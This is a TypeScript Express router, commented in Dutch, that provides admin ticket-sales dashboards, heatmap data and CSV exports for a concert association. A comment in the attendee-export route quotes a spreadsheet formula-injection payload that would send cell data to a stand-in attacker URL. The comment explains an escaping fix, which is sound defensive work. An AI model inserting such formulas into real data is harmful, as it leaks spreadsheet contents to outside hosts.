/** Overzichten voor de beheerder: dashboard, verkoop, bezetting en verwachting. */

import { Router, Response } from 'express';
import db from '../../database/connection';
import { authenticateToken, requireRole, AuthRequest } from '../../middleware/auth';
import { asyncHandler, ApiError } from '../../middleware/errorHandler';
import { getConcertTicketStats, exportAttendeeList } from '../../services/ticketing';
import { getSalesPredictionSummary } from '../../services/salesPredictions';
import { getPaymentStatus, getPaymentProvider, dienstUitKenmerk } from '../../services/payments';
import { csvBestand } from '../../utils/csv';
import { bijlageKopregel } from '../../utils/contentDisposition';

const router = Router();

/**
 * @swagger
 * /tickets/dashboard/{concertId}:
 *   get:
 *     summary: Get ticket dashboard stats for a concert
 *     tags: [Tickets Admin]
 */
router.get(
  '/tickets/dashboard/:concertId',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { concertId } = req.params;

    // Verify concert belongs to user's association
    const concert = db
      .prepare(
        `
        SELECT id, name, date, location
        FROM concerts
        WHERE id = ? AND association_id = ?
    `,
      )
      .get(concertId, req.user!.associationId) as
      | {
          id: string;
          name: string;
          date: string;
          location: string | null;
        }
      | undefined;

    if (!concert) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    // Get ticket types with sales data
    const ticketTypes = db
      .prepare(
        `
        SELECT
            id,
            name,
            price,
            quantity,
            sold
        FROM ticket_types
        WHERE concert_id = ?
    `,
      )
      .all(concertId) as {
      id: string;
      name: string;
      price: number;
      quantity: number;
      sold: number;
    }[];

    // Calculate totals
    const totalCapacity = ticketTypes.reduce((sum, tt) => sum + tt.quantity, 0);
    const totalTicketsSold = ticketTypes.reduce((sum, tt) => sum + tt.sold, 0);

    // Calculate revenue
    const now = new Date();
    const todayStart = new Date(now.getFullYear(), now.getMonth(), now.getDate()).toISOString();
    const weekStart = new Date(now.getFullYear(), now.getMonth(), now.getDate() - 7).toISOString();

    const revenueResult = db
      .prepare(
        `
        SELECT
            SUM(CASE WHEN o.paid_at >= ? THEN o.total - o.refunded_amount ELSE 0 END) as revenue_today,
            SUM(CASE WHEN o.paid_at >= ? THEN o.total - o.refunded_amount ELSE 0 END) as revenue_week,
            SUM(o.total - o.refunded_amount) as revenue_all_time
        FROM ticket_orders o
        WHERE o.concert_id = ? AND o.status = 'paid'
    `,
      )
      .get(todayStart, weekStart, concertId) as {
      revenue_today: number | null;
      revenue_week: number | null;
      revenue_all_time: number | null;
    };

    // Get sales over time (last 30 days)
    const thirtyDaysAgo = new Date(now.getTime() - 30 * 24 * 60 * 60 * 1000).toISOString().split('T')[0];
    const salesOverTime = db
      .prepare(
        `
        SELECT
            DATE(o.paid_at) as date,
            COUNT(DISTINCT t.id) as tickets_sold,
            SUM(o.total - o.refunded_amount) as revenue
        FROM ticket_orders o
        JOIN tickets t ON t.order_id = o.id
        WHERE o.concert_id = ? AND o.status = 'paid' AND DATE(o.paid_at) >= ?
        GROUP BY DATE(o.paid_at)
        ORDER BY date ASC
    `,
      )
      .all(concertId, thirtyDaysAgo) as {
      date: string;
      tickets_sold: number;
      revenue: number;
    }[];

    // Get recent orders
    const recentOrders = db
      .prepare(
        `
        SELECT
            o.id,
            o.buyer_name,
            o.buyer_email,
            o.total,
            o.status,
            o.created_at,
            (SELECT COUNT(*) FROM tickets t WHERE t.order_id = o.id) as ticket_count
        FROM ticket_orders o
        WHERE o.concert_id = ?
        ORDER BY o.created_at DESC
        LIMIT 10
    `,
      )
      .all(concertId) as {
      id: string;
      buyer_name: string;
      buyer_email: string;
      total: number;
      status: string;
      created_at: string;
      ticket_count: number;
    }[];

    // Get guest list count
    const guestListResult = db
      .prepare(
        `
        SELECT COALESCE(SUM(ticket_count), 0) as total
        FROM guest_list
        WHERE concert_id = ?
    `,
      )
      .get(concertId) as { total: number };

    res.json({
      concertId: concert.id,
      concertName: concert.name,
      concertDate: concert.date,
      concertLocation: concert.location,
      totalTicketsSold,
      totalCapacity,
      revenueToday: revenueResult.revenue_today || 0,
      revenueThisWeek: revenueResult.revenue_week || 0,
      revenueAllTime: revenueResult.revenue_all_time || 0,
      ticketTypes: ticketTypes.map((tt) => ({
        id: tt.id,
        name: tt.name,
        price: tt.price,
        quantity: tt.quantity,
        sold: tt.sold,
        available: tt.quantity - tt.sold,
        revenue: tt.price * tt.sold,
      })),
      salesOverTime: salesOverTime.map((s) => ({
        date: s.date,
        ticketsSold: s.tickets_sold,
        revenue: s.revenue,
      })),
      recentOrders: recentOrders.map((o) => ({
        id: o.id,
        buyerName: o.buyer_name,
        buyerEmail: o.buyer_email,
        total: o.total,
        ticketCount: o.ticket_count,
        status: o.status,
        createdAt: o.created_at,
      })),
      guestListTickets: guestListResult.total,
    });
  }),
);

/**
 * @swagger
 * /tickets/sales:
 *   get:
 *     summary: Get all ticket sales/orders for admin overview
 *     tags: [Tickets Admin]
 */
router.get(
  '/tickets/sales',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { concertId, status, startDate, endDate, page = '1', limit = '50' } = req.query;

    // `parseInt('abc', 10)` is NaN, en Math.max en Math.min geven die NaN
    // ongemoeid door: `Math.max(1, NaN)` is NaN. Zonder de terugval hieronder
    // kwamen NaN als LIMIT en NaN als OFFSET in de query terecht en antwoordde
    // het verkoopoverzicht met een 500. Een beheerder die op een adres met een
    // rommelige ?page= belandt - een verlopen bladwijzer, een link uit een
    // e-mail - kreeg dus een storing te zien in plaats van de eerste pagina.
    // De standaardwaarden hierboven vangen alleen een ontbrekende parameter
    // op, niet een parameter die er wel is maar geen getal bevat.
    const pageNum = Math.max(1, parseInt(page as string, 10) || 1);
    const limitNum = Math.min(100, Math.max(1, parseInt(limit as string, 10) || 50));
    const offset = (pageNum - 1) * limitNum;

    // Build query conditions
    const conditions: string[] = ['c.association_id = ?'];
    const params: unknown[] = [req.user!.associationId];

    if (concertId) {
      conditions.push('o.concert_id = ?');
      params.push(concertId);
    }

    if (status) {
      conditions.push('o.status = ?');
      params.push(status);
    }

    if (startDate) {
      conditions.push('o.created_at >= ?');
      params.push(startDate);
    }

    if (endDate) {
      conditions.push('o.created_at <= ?');
      params.push(endDate);
    }

    const whereClause = conditions.join(' AND ');

    // Get total count
    const countResult = db
      .prepare(
        `
        SELECT COUNT(*) as count
        FROM ticket_orders o
        JOIN concerts c ON o.concert_id = c.id
        WHERE ${whereClause}
    `,
      )
      .get(...params) as { count: number };

    // Get orders with details
    const orders = db
      .prepare(
        `
        SELECT
            o.id,
            o.concert_id,
            o.total,
            o.payment_fee,
            o.refunded_amount,
            o.status,
            o.payment_id,
            o.payment_method,
            o.buyer_name,
            o.buyer_email,
            o.buyer_phone,
            o.expires_at,
            o.paid_at,
            o.created_at,
            o.updated_at,
            c.name as concert_name,
            c.date as concert_date,
            c.location as concert_location,
            (SELECT COUNT(*) FROM tickets t WHERE t.order_id = o.id) as ticket_count
        FROM ticket_orders o
        JOIN concerts c ON o.concert_id = c.id
        WHERE ${whereClause}
        ORDER BY o.created_at DESC
        LIMIT ? OFFSET ?
    `,
      )
      .all(...params, limitNum, offset) as {
      id: string;
      concert_id: string;
      total: number;
      payment_fee: number;
      refunded_amount: number;
      status: string;
      payment_id: string | null;
      payment_method: string | null;
      buyer_name: string;
      buyer_email: string;
      buyer_phone: string | null;
      expires_at: string | null;
      paid_at: string | null;
      created_at: string;
      updated_at: string;
      concert_name: string;
      concert_date: string;
      concert_location: string | null;
      ticket_count: number;
    }[];

    // Get order items for each order
    const orderIds = orders.map((o) => o.id);
    const orderItemsMap: Record<string, { ticketTypeId: string; name: string; quantity: number; unitPrice: number }[]> =
      {};

    if (orderIds.length > 0) {
      const orderItems = db
        .prepare(
          `
            SELECT
                oi.order_id,
                oi.ticket_type_id,
                oi.quantity,
                oi.unit_price,
                tt.name
            FROM ticket_order_items oi
            JOIN ticket_types tt ON oi.ticket_type_id = tt.id
            WHERE oi.order_id IN (${orderIds.map(() => '?').join(',')})
        `,
        )
        .all(...orderIds) as {
        order_id: string;
        ticket_type_id: string;
        quantity: number;
        unit_price: number;
        name: string;
      }[];

      for (const item of orderItems) {
        if (!orderItemsMap[item.order_id]) {
          orderItemsMap[item.order_id] = [];
        }
        orderItemsMap[item.order_id].push({
          ticketTypeId: item.ticket_type_id,
          name: item.name,
          quantity: item.quantity,
          unitPrice: item.unit_price,
        });
      }
    }

    // Calculate summary stats
    const statsResult = db
      .prepare(
        `
        SELECT
            -- SUM over nul rijen is NULL; de tellers toonden dan niets in
            -- plaats van 0.
            COUNT(*) as total_orders,
            COALESCE(SUM(CASE WHEN o.status = 'paid' THEN 1 ELSE 0 END), 0) as paid_orders,
            COALESCE(SUM(CASE WHEN o.status = 'paid' THEN o.total - o.refunded_amount ELSE 0 END), 0) as total_revenue,
            COALESCE(SUM(CASE WHEN o.status = 'pending' THEN 1 ELSE 0 END), 0) as pending_orders,
            COALESCE(SUM(CASE WHEN o.status = 'refunded' THEN 1 ELSE 0 END), 0) as refunded_orders
        FROM ticket_orders o
        JOIN concerts c ON o.concert_id = c.id
        WHERE ${whereClause}
    `,
      )
      .get(...params) as {
      total_orders: number;
      paid_orders: number;
      total_revenue: number;
      pending_orders: number;
      refunded_orders: number;
    };

    res.json({
      orders: orders.map((o) => ({
        id: o.id,
        concertId: o.concert_id,
        concertName: o.concert_name,
        concertDate: o.concert_date,
        concertLocation: o.concert_location,
        total: o.total,
        paymentFee: o.payment_fee,
        refundedAmount: o.refunded_amount,
        status: o.status,
        paymentId: o.payment_id,
        paymentMethod: o.payment_method,
        buyerName: o.buyer_name,
        buyerEmail: o.buyer_email,
        buyerPhone: o.buyer_phone,
        expiresAt: o.expires_at,
        paidAt: o.paid_at,
        createdAt: o.created_at,
        updatedAt: o.updated_at,
        ticketCount: o.ticket_count,
        items: orderItemsMap[o.id] || [],
      })),
      pagination: {
        page: pageNum,
        limit: limitNum,
        total: countResult.count,
        totalPages: Math.ceil(countResult.count / limitNum),
      },
      summary: {
        totalOrders: statsResult.total_orders,
        paidOrders: statsResult.paid_orders,
        totalRevenue: statsResult.total_revenue || 0,
        pendingOrders: statsResult.pending_orders,
        refundedOrders: statsResult.refunded_orders,
      },
    });
  }),
);

/**
 * @swagger
 * /concerts/{id}/ticket-stats:
 *   get:
 *     summary: Get ticket sales statistics for a concert
 *     tags: [Tickets Admin]
 */
router.get(
  '/concerts/:id/ticket-stats',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { id: concertId } = req.params;

    // Verify concert belongs to user's association
    const concert = db
      .prepare(
        `
        SELECT id FROM concerts WHERE id = ? AND association_id = ?
    `,
      )
      .get(concertId, req.user!.associationId) as { id: string } | undefined;

    if (!concert) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    const stats = getConcertTicketStats(concertId);

    if (!stats) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    res.json(stats);
  }),
);

/**
 * @swagger
 * /concerts/{id}/seats/heatmap-data:
 *   get:
 *     summary: Get seat sales heatmap data for a concert
 *     tags: [Tickets Admin]
 *     description: Returns sales velocity, popularity, and price performance data per section/seat
 *     parameters:
 *       - in: path
 *         name: id
 *         required: true
 *         schema:
 *           type: string
 *           format: uuid
 *         description: Concert ID
 *     responses:
 *       200:
 *         description: Heatmap data with section and seat metrics
 *       404:
 *         description: Concert not found
 */
router.get(
  '/concerts/:id/seats/heatmap-data',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { id: concertId } = req.params;

    // Verify concert belongs to user's association
    const concert = db
      .prepare(
        `
        SELECT c.id, c.name, c.date, c.association_id
        FROM concerts c
        WHERE c.id = ? AND c.association_id = ?
    `,
      )
      .get(concertId, req.user!.associationId) as
      | {
          id: string;
          name: string;
          date: string;
          association_id: string;
        }
      | undefined;

    if (!concert) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    // Get ticket types for this concert
    const ticketTypes = db
      .prepare(
        `
        SELECT id, name, price, quantity, sold, sale_start, sale_end
        FROM ticket_types
        WHERE concert_id = ?
    `,
      )
      .all(concertId) as {
      id: string;
      name: string;
      price: number;
      quantity: number;
      sold: number;
      sale_start: string | null;
      sale_end: string | null;
    }[];

    // Get all sold tickets with their sale timestamps
    const soldTickets = db
      .prepare(
        `
        SELECT
            t.id,
            t.ticket_type_id,
            t.seat_info,
            t.created_at as sold_at,
            t.status,
            tt.name as ticket_type_name,
            tt.price,
            tt.sale_start
        FROM tickets t
        JOIN ticket_types tt ON t.ticket_type_id = tt.id
        WHERE tt.concert_id = ? AND t.status IN ('valid', 'used')
        ORDER BY t.created_at ASC
    `,
      )
      .all(concertId) as {
      id: string;
      ticket_type_id: string;
      seat_info: string | null;
      sold_at: string;
      status: string;
      ticket_type_name: string;
      price: number;
      sale_start: string | null;
    }[];

    // Calculate total capacity and sold
    const totalCapacity = ticketTypes.reduce((sum, tt) => sum + tt.quantity, 0);
    const totalSold = ticketTypes.reduce((sum, tt) => sum + tt.sold, 0);

    // Determine sales period
    const salesPeriodStart =
      ticketTypes.reduce(
        (earliest, tt) => {
          if (!tt.sale_start) return earliest;
          return earliest && earliest < tt.sale_start ? earliest : tt.sale_start;
        },
        null as string | null,
      ) || concert.date;

    const now = new Date().toISOString();
    const salesPeriodEnd = now < concert.date ? now : concert.date;

    // Calculate section-level metrics (using ticket types as sections)
    const sectionData = ticketTypes.map((tt) => {
      const sectionTickets = soldTickets.filter((t) => t.ticket_type_id === tt.id);
      const revenue = sectionTickets.length * tt.price;

      // Calculate sales velocity (tickets per day)
      const saleStartDate = tt.sale_start ? new Date(tt.sale_start) : new Date(salesPeriodStart);
      const daysSinceStart = Math.max(1, (new Date().getTime() - saleStartDate.getTime()) / (1000 * 60 * 60 * 24));
      const salesVelocity = tt.sold / daysSinceStart;

      // Calculate time to sell out (if sold out)
      let timeToSellOut: number | null = null;
      if (tt.sold >= tt.quantity && sectionTickets.length > 0) {
        const firstSale = new Date(sectionTickets[0].sold_at);
        const lastSale = new Date(sectionTickets[sectionTickets.length - 1].sold_at);
        timeToSellOut = (lastSale.getTime() - firstSale.getTime()) / (1000 * 60 * 60); // hours
      }

      // Calculate popularity score (0-100)
      const percentSold = tt.quantity > 0 ? (tt.sold / tt.quantity) * 100 : 0;
      const velocityBonus = Math.min(20, salesVelocity * 5);
      const popularityScore = Math.min(100, percentSold * 0.8 + velocityBonus);

      // Calculate price performance score (0-100)
      // Higher price with high sales = better performance
      const avgPrice = ticketTypes.reduce((sum, t) => sum + t.price, 0) / ticketTypes.length || 1;
      const priceRatio = tt.price / avgPrice;
      const salesRatio = tt.quantity > 0 ? tt.sold / tt.quantity : 0;
      const pricePerformanceScore = Math.min(100, salesRatio * 100 * (0.5 + priceRatio * 0.5));

      return {
        sectionId: tt.id,
        sectionName: tt.name,
        capacity: tt.quantity,
        sold: tt.sold,
        revenue,
        averagePrice: tt.price,
        salesVelocity: Math.round(salesVelocity * 100) / 100,
        timeToSellOut,
        popularityScore: Math.round(popularityScore),
        pricePerformanceScore: Math.round(pricePerformanceScore),
      };
    });

    // Define seat data type
    type SeatDataItem = {
      seatId: string;
      sectionId: string;
      rowLabel: string;
      seatLabel: string;
      x: number;
      y: number;
      status: 'sold' | 'available' | 'reserved' | 'held';
      soldAt: string | null;
      price: number | null;
      ticketTypeId: string;
      ticketTypeName: string;
      timeToSell: number | null;
      salesSpeedPercentile: number | null;
    };

    // Calculate seat-level metrics (simulated from ticket data since we don't have actual seats)
    // In a real implementation, this would map to actual venue seat data
    const seatData: SeatDataItem[] = soldTickets.map((ticket) => {
      const ticketType = ticketTypes.find((tt) => tt.id === ticket.ticket_type_id);
      const saleStart = ticket.sale_start ? new Date(ticket.sale_start) : new Date(salesPeriodStart);
      const soldAt = new Date(ticket.sold_at);
      const timeToSell = (soldAt.getTime() - saleStart.getTime()) / 1000; // seconds

      // Calculate sales speed percentile (where in the selling order this ticket was)
      const sectionTickets = soldTickets.filter((t) => t.ticket_type_id === ticket.ticket_type_id);
      const positionInSection = sectionTickets.findIndex((t) => t.id === ticket.id);
      const salesSpeedPercentile =
        sectionTickets.length > 1 ? Math.round((1 - positionInSection / (sectionTickets.length - 1)) * 100) : 50;

      // Generate pseudo-coordinates for visualization (grid layout)
      const sectionIndex = ticketTypes.findIndex((tt) => tt.id === ticket.ticket_type_id);
      const seatsPerRow = Math.ceil(Math.sqrt(ticketType?.quantity || 10));
      const row = Math.floor(positionInSection / seatsPerRow);
      const col = positionInSection % seatsPerRow;

      return {
        seatId: ticket.id,
        sectionId: ticket.ticket_type_id,
        rowLabel: `R${row + 1}`,
        seatLabel: `${col + 1}`,
        x: sectionIndex * 150 + col * 20 + 50,
        y: row * 20 + 80,
        status: 'sold' as const,
        soldAt: ticket.sold_at,
        price: ticket.price,
        ticketTypeId: ticket.ticket_type_id,
        ticketTypeName: ticket.ticket_type_name,
        timeToSell,
        salesSpeedPercentile,
      };
    });

    // Add unsold seat placeholders
    ticketTypes.forEach((tt, sectionIndex) => {
      const soldInSection = soldTickets.filter((t) => t.ticket_type_id === tt.id).length;
      const unsoldCount = tt.quantity - soldInSection;
      const seatsPerRow = Math.ceil(Math.sqrt(tt.quantity));

      for (let i = 0; i < unsoldCount; i++) {
        const position = soldInSection + i;
        const row = Math.floor(position / seatsPerRow);
        const col = position % seatsPerRow;

        seatData.push({
          seatId: `unsold-${tt.id}-${i}`,
          sectionId: tt.id,
          rowLabel: `R${row + 1}`,
          seatLabel: `${col + 1}`,
          x: sectionIndex * 150 + col * 20 + 50,
          y: row * 20 + 80,
          status: 'available',
          soldAt: null,
          price: tt.price,
          ticketTypeId: tt.id,
          ticketTypeName: tt.name,
          timeToSell: null,
          salesSpeedPercentile: null,
        });
      }
    });

    res.json({
      concertId: concert.id,
      concertName: concert.name,
      concertDate: concert.date,
      totalCapacity,
      totalSold,
      sections: sectionData,
      seats: seatData,
      salesPeriodStart,
      salesPeriodEnd,
    });
  }),
);

/**
 * @swagger
 * /concerts/{id}/attendees:
 *   get:
 *     summary: Export attendee list for a concert
 *     tags: [Tickets Admin]
 */
router.get(
  '/concerts/:id/attendees',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { id: concertId } = req.params;
    const { format } = req.query;

    // Verify concert belongs to user's association
    const concert = db
      .prepare(
        `
        SELECT id, name FROM concerts WHERE id = ? AND association_id = ?
    `,
      )
      .get(concertId, req.user!.associationId) as { id: string; name: string } | undefined;

    if (!concert) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    const attendees = exportAttendeeList(concertId);

    if (format === 'csv') {
      // Elk veld werd hier wel in aanhalingstekens gezet, maar de
      // aanhalingstekens erin werden niet verdubbeld. Een koper die zich
      // `Jan "Bassie" de Vries` noemt sloot het veld daarmee halverwege af:
      // zijn e-mailadres schoof naar de kolom Naam, en omdat de kolomtelling
      // van die rij niet meer klopte liep ook elke rij erna scheef. De
      // vereniging las die lijst bij de deur af.
      //
      // Formules stonden er evenmin tegen in de weg: een koper die zijn naam
      // `=HYPERLINK("http://kwaad/"&A1,"klik")` maakt laat die uitvoeren zodra
      // iemand de bezoekerslijst in Excel opent, en ziet daar alleen een link.
      // Het scheidingsteken blijft de komma, zoals de kopregel altijd al had.
      const csv = csvBestand(
        ['Ticket Code', 'Buyer Name', 'Email', 'Ticket Type', 'Seat Info', 'Status', 'Purchase Date', 'Used At'],
        attendees.map((a) => [
          a.ticketCode,
          a.buyerName,
          a.buyerEmail,
          a.ticketType,
          a.seatInfo || '',
          a.status,
          a.purchaseDate,
          a.usedAt || '',
        ]),
      );

      res.setHeader('Content-Type', 'text/csv');
      // De concertnaam werd kaalgeslagen met `[^a-z0-9]/gi` om de met de hand
      // samengestelde kopregel heel te houden: een ř erin liet Node anders de
      // hele kopregel weigeren met ERR_INVALID_CHAR, en dat werd een
      // foutmelding 500 in plaats van een download. De prijs was de naam zelf -
      // "Café Chantant" werd "Caf__Chantant". bijlageKopregel codeert het
      // teken, dus het strippen kan eruit.
      res.setHeader('Content-Disposition', bijlageKopregel(`attendees-${concert.name}.csv`, 'attendees.csv'));
      res.send(csv);
      return;
    }

    res.json(attendees);
  }),
);

/**
 * @swagger
 * /tickets/sales/{orderId}/payment-details:
 *   get:
 *     summary: Get payment details from Mollie/Stripe for an order
 *     tags: [Tickets Admin]
 */
router.get(
  '/tickets/sales/:orderId/payment-details',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { orderId } = req.params;

    // Get order with payment info
    const order = db
      .prepare(
        `
        SELECT o.id, o.payment_id, o.status
        FROM ticket_orders o
        JOIN concerts c ON o.concert_id = c.id
        WHERE o.id = ? AND c.association_id = ?
    `,
      )
      .get(orderId, req.user!.associationId) as
      | {
          id: string;
          payment_id: string | null;
          status: string;
        }
      | undefined;

    if (!order) {
      throw new ApiError(404, 'Bestelling niet gevonden.');
    }

    if (!order.payment_id) {
      res.json({
        orderId: order.id,
        paymentId: null,
        provider: null,
        details: null,
      });
      return;
    }

    // Fetch payment details from provider
    const paymentDetails = await getPaymentStatus(order.payment_id, req.user!.associationId);
    const provider = dienstUitKenmerk(order.payment_id) ?? getPaymentProvider(req.user!.associationId);

    res.json({
      orderId: order.id,
      paymentId: order.payment_id,
      provider,
      details: paymentDetails,
    });
  }),
);

/**
 * @swagger
 * /tickets/sales/export:
 *   get:
 *     summary: Export all sales data as CSV
 *     tags: [Tickets Admin]
 */
router.get(
  '/tickets/sales/export',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { concertId, status, startDate, endDate } = req.query;

    // Build query conditions
    const conditions: string[] = ['c.association_id = ?'];
    const params: unknown[] = [req.user!.associationId];

    if (concertId) {
      conditions.push('o.concert_id = ?');
      params.push(concertId);
    }

    if (status) {
      conditions.push('o.status = ?');
      params.push(status);
    }

    if (startDate) {
      conditions.push('o.created_at >= ?');
      params.push(startDate);
    }

    if (endDate) {
      conditions.push('o.created_at <= ?');
      params.push(endDate);
    }

    const whereClause = conditions.join(' AND ');

    const orders = db
      .prepare(
        `
        SELECT
            o.id as order_id,
            o.buyer_name,
            o.buyer_email,
            o.buyer_phone,
            o.total,
            o.payment_fee,
            o.refunded_amount,
            o.status,
            o.payment_id,
            o.payment_method,
            o.paid_at,
            o.created_at,
            c.name as concert_name,
            c.date as concert_date,
            GROUP_CONCAT(tt.name || ' x' || oi.quantity, ', ') as items
        FROM ticket_orders o
        JOIN concerts c ON o.concert_id = c.id
        LEFT JOIN ticket_order_items oi ON oi.order_id = o.id
        LEFT JOIN ticket_types tt ON oi.ticket_type_id = tt.id
        WHERE ${whereClause}
        GROUP BY o.id
        ORDER BY o.created_at DESC
    `,
      )
      .all(...params) as {
      order_id: string;
      buyer_name: string;
      buyer_email: string;
      buyer_phone: string | null;
      total: number;
      payment_fee: number;
      refunded_amount: number;
      status: string;
      payment_id: string | null;
      payment_method: string | null;
      paid_at: string | null;
      created_at: string;
      concert_name: string;
      concert_date: string;
      items: string | null;
    }[];

    // Dezelfde fout als bij de bezoekerslijst, en hier met meer schade: dit is
    // de omzetregistratie. Elk veld werd gequoot zonder de aanhalingstekens
    // erin te verdubbelen, dus een kopersnaam als `Jan "Bassie" de Vries` liet
    // het bedrag in de kolom Status belanden - en alles erna in de kolom
    // ernaast, tot het eind van het bestand. Ook de concertnaam en de
    // regeltekst (`items`) komen uit invoer en kunnen een aanhalingsteken
    // dragen.
    //
    // En een koper die zijn naam met `=` laat beginnen kreeg die als formule
    // uitgevoerd in de boekhouding van de vereniging. Komma als
    // scheidingsteken, net als voorheen: deze export wordt elders ingelezen.
    //
    // `total` blijft door toFixed(2) gaan zodat het bedrag twee decimalen
    // houdt; het is daarna tekst zonder formuleteken vooraan.
    const csv = csvBestand(
      [
        'Order ID',
        'Concert',
        'Concert Date',
        'Buyer Name',
        'Email',
        'Phone',
        'Items',
        'Total',
        'Status',
        'Payment ID',
        'Payment Method',
        'Paid At',
        'Created At',
        'Payment Fee',
        'Refunded',
      ],
      orders.map((o) => [
        o.order_id,
        o.concert_name,
        o.concert_date,
        o.buyer_name,
        o.buyer_email,
        o.buyer_phone || '',
        o.items || '',
        o.total.toFixed(2),
        o.status,
        o.payment_id || '',
        o.payment_method || '',
        o.paid_at || '',
        o.created_at,
        o.payment_fee.toFixed(2),
        o.refunded_amount.toFixed(2),
      ]),
    );

    res.setHeader('Content-Type', 'text/csv');
    // Bewust niet via bijlageKopregel: een vaste naam plus een ISO-datum, dus
    // geen gebruikersinvoer die de kopregel kan verminken.
    res.setHeader(
      'Content-Disposition',
      `attachment; filename="ticket-sales-${new Date().toISOString().split('T')[0]}.csv"`,
    );
    res.send(csv);
  }),
);

/**
 * @swagger
 * /concerts/{id}/tickets/predictions:
 *   get:
 *     summary: Get AI-based ticket sales predictions for a concert
 *     tags: [Tickets Admin]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: path
 *         name: id
 *         required: true
 *         schema:
 *           type: string
 *         description: Concert ID
 *     responses:
 *       200:
 *         description: Sales prediction data
 *       403:
 *         description: Admin access required
 *       404:
 *         description: Concert not found
 */
router.get(
  '/concerts/:id/tickets/predictions',
  authenticateToken,
  requireRole('admin'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { id: concertId } = req.params;

    // Verify concert exists and belongs to user's association
    const concert = db
      .prepare(
        `
        SELECT id, name, date, venue_type, concert_type
        FROM concerts
        WHERE id = ? AND association_id = ?
    `,
      )
      .get(concertId, req.user!.associationId) as
      | {
          id: string;
          name: string;
          date: string;
          venue_type: string | null;
          concert_type: string | null;
        }
      | undefined;

    if (!concert) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    // Get sales prediction data
    const predictionData = getSalesPredictionSummary(concertId);

    res.json({
      concert: {
        id: concert.id,
        name: concert.name,
        date: concert.date,
        venueType: concert.venue_type,
        concertType: concert.concert_type,
      },
      ...predictionData,
    });
  }),
);

export default router;
